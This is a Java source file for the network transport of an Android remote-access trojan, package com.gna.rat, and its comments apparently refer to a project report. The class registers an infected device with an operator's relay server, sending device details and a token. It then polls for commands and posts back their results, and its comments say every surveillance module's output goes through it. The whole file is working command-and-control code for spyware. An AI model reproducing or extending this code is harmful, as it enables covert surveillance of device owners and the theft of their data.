package com.gna.rat;

import org.json.JSONException;
import org.json.JSONObject;

/**
 * The relay transport (report Figure 3.5, Layer B).
 *
 * This is the ONLY class in the payload that opens a socket. Every
 * surveillance module funnels its output through here, so there is exactly
 * one audited network path (report Section 3.4).
 *
 * Every call is outbound. The payload never binds, never listens and never
 * accepts a connection - that is what lets it work behind carrier-grade NAT
 * without port forwarding.
 */
public final class RelayTransport {

    private static final int CONNECT_TIMEOUT_MS = 15000;
    private static final int READ_TIMEOUT_MS = 30000;

    private final String baseUrl;

    public RelayTransport(String baseUrl) {
        // Strip a trailing slash so path concatenation stays predictable.
        this.baseUrl = baseUrl.endsWith("/")
                ? baseUrl.substring(0, baseUrl.length() - 1)
                : baseUrl;
    }

    /** A command collected from the relay, ready for dispatch. */
    public static final class Command {
        public final int cmdId;
        public final String cmdType;
        public final String cmdArg;

        Command(int cmdId, String cmdType, String cmdArg) {
            this.cmdId = cmdId;
            this.cmdType = cmdType;
            this.cmdArg = cmdArg == null ? "" : cmdArg;
        }
    }

    /**
     * Register with the relay and learn the poll interval.
     *
     * The relay validates the device id against its allow-list; an unknown id
     * is refused, so an arbitrary device cannot join the fleet and start
     * receiving commands (report Section 4.6).
     */
    public void register(String deviceId, String operatorToken) throws Exception {
        JSONObject body = new JSONObject();
        body.put("device_id", deviceId);
        body.put("model", android.os.Build.MODEL);
        body.put("sdk", android.os.Build.VERSION.SDK_INT);
        body.put("android_release", android.os.Build.VERSION.RELEASE);
        body.put("manufacturer", android.os.Build.MANUFACTURER);
        body.put("battery", Battery.level());
        body.put("session_token", operatorToken);

        JSONObject resp = post("/register", body, operatorToken);
        if (!resp.optBoolean("ok", false)) {
            throw new IllegalStateException("registration refused: "
                    + resp.optString("error", "unknown"));
        }
    }

    /**
     * One poll cycle.
     *
     * Report Algorithm 4.2: open an outbound request, read the response,
     * and if it contains a command, dispatch it and send the result back
     * over the same channel. The command and its result share one request
     * cycle, which halves the round trips per command.
     *
     * @return the command to execute, or null if the queue was empty
     */
    public Command poll(String deviceId, String operatorToken) throws Exception {
        JSONObject body = new JSONObject();
        body.put("device_id", deviceId);
        body.put("battery", Battery.level());

        JSONObject resp = post("/poll", body, operatorToken);
        if (!resp.optBoolean("ok", false)) {
            throw new IllegalStateException("poll refused: "
                    + resp.optString("error", "unknown"));
        }
        org.json.JSONArray cmds = resp.optJSONArray("commands");
        if (cmds == null || cmds.length() == 0) {
            return null;
        }
        JSONObject first = cmds.getJSONObject(0);
        return new Command(
                first.optInt("cmd_id"),
                first.optString("cmd_type"),
                first.optString("cmd_arg"));
    }

    /** Post a result back for a command that was collected by poll(). */
    public void postResult(String deviceId, String operatorToken, int cmdId,
                            String status, String payload) throws Exception {
        JSONObject body = new JSONObject();
        body.put("cmd_id", cmdId);
        body.put("device_id", deviceId);
        body.put("status", status);
        body.put("payload", payload);
        post("/result", body, operatorToken);
    }

    private JSONObject post(String path, JSONObject body, String token)
            throws Exception {
        java.net.URL url = new java.net.URL(baseUrl + path);
        java.net.HttpURLConnection conn =
                (java.net.HttpURLConnection) url.openConnection();
        try {
            conn.setRequestMethod("POST");
            conn.setConnectTimeout(CONNECT_TIMEOUT_MS);
            conn.setReadTimeout(READ_TIMEOUT_MS);
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/json; charset=utf-8");
            if (token != null && !token.isEmpty()) {
                conn.setRequestProperty("X-Operator-Token", token);
            }

            byte[] raw = body.toString().getBytes("UTF-8");
            conn.setFixedLengthStreamingMode(raw.length);
            try (java.io.OutputStream os = conn.getOutputStream()) {
                os.write(raw);
            }

            int code = conn.getResponseCode();
            java.io.InputStream is = (code >= 200 && code < 300)
                    ? conn.getInputStream()
                    : conn.getErrorStream();
            String text = "";
            if (is != null) {
                try (java.io.BufferedReader br = new java.io.BufferedReader(
                        new java.io.InputStreamReader(is, "UTF-8"))) {
                    StringBuilder sb = new StringBuilder();
                    String line;
                    while ((line = br.readLine()) != null) {
                        sb.append(line);
                    }
                    text = sb.toString();
                }
            }
            if (text.isEmpty()) {
                throw new IllegalStateException("empty response from relay (HTTP "
                        + code + ")");
            }
            try {
                return new JSONObject(text);
            } catch (JSONException e) {
                throw new IllegalStateException("bad JSON from relay: " + text);
            }
        } finally {
            conn.disconnect();
        }
    }
}
